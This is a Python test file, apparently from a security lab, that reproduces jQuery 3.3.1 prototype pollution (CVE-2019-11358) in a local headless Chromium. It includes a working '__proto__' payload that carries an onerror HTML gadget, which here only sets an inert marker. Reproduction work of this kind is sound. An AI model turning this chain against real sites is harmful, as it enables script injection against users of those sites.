"""jQuery 3.3.1 deep-extend gadget, reproduced in Chromium on Kali.

The test is deliberately local and inert: it serves ``labs/jquery-extend`` over
loopback, loads the vendored jQuery 3.3.1, and proves the two halves:

* ``$.extend(true, {}, data)`` with a ``__proto__`` key pollutes
  ``Object.prototype`` (CVE-2019-11358);
* the page's ``cfg.backLink`` read reaches ``.html()`` and executes an inert
  marker (the gadget).

It is skipped on Windows (AGENTS.md execution-host rule), when Playwright is
absent, or when the vendored jQuery file has not been fetched. It never opens a
third-party page.
"""
from __future__ import annotations

import importlib.util
import json
import sys
import threading
import unittest
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import quote

ROOT = Path(__file__).resolve().parents[1]
LAB = ROOT / "labs" / "jquery-extend"
JQUERY = LAB / "jquery-3.3.1.min.js"
PAYLOAD = {"__proto__": {"backLink":
                        "<img src=x onerror=\"window.__jquery_gadget_owned='yes'\">"}}
MARKER = "window.__jquery_gadget_owned"


class _Quiet(SimpleHTTPRequestHandler):
    def log_message(self, *_args):
        pass


@unittest.skipIf(sys.platform == "win32", "browser lab runs on Kali only")
@unittest.skipUnless(importlib.util.find_spec("playwright"),
                     "Playwright is not installed in this interpreter")
@unittest.skipUnless(JQUERY.exists(),
                     "vendored jquery-3.3.1.min.js is absent; see labs/jquery-extend/README.md")
class JqueryExtendGadgetTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        handler = lambda *args, **kwargs: _Quiet(  # noqa: E731
            *args, directory=str(LAB), **kwargs)
        cls.server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        cls.thread = threading.Thread(target=cls.server.serve_forever,
                                      daemon=True)
        cls.thread.start()
        cls.base = f"http://127.0.0.1:{cls.server.server_address[1]}/index.html"

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()

    def _open(self):
        from playwright.sync_api import sync_playwright
        return sync_playwright().start()

    def test_proto_pollution_reaches_the_html_gadget(self):
        pw = self._open()
        browser = pw.chromium.launch(headless=True)
        try:
            page = browser.new_page()
            page.goto(self.base + "#" + quote(json.dumps(PAYLOAD), safe=""))
            page.wait_for_function(
                f"{MARKER} === 'yes'", timeout=5000)
            self.assertEqual(page.evaluate("jQuery.fn.jquery"), "3.3.1")
            self.assertEqual(page.evaluate(MARKER), "yes")
        finally:
            browser.close()
            pw.stop()

    def test_clean_hash_does_not_set_the_marker(self):
        pw = self._open()
        browser = pw.chromium.launch(headless=True)
        try:
            page = browser.new_page()
            page.goto(self.base)
            self.assertEqual(page.evaluate(f"typeof {MARKER}"), "undefined")
        finally:
            browser.close()
            pw.stop()


if __name__ == "__main__":
    unittest.main()
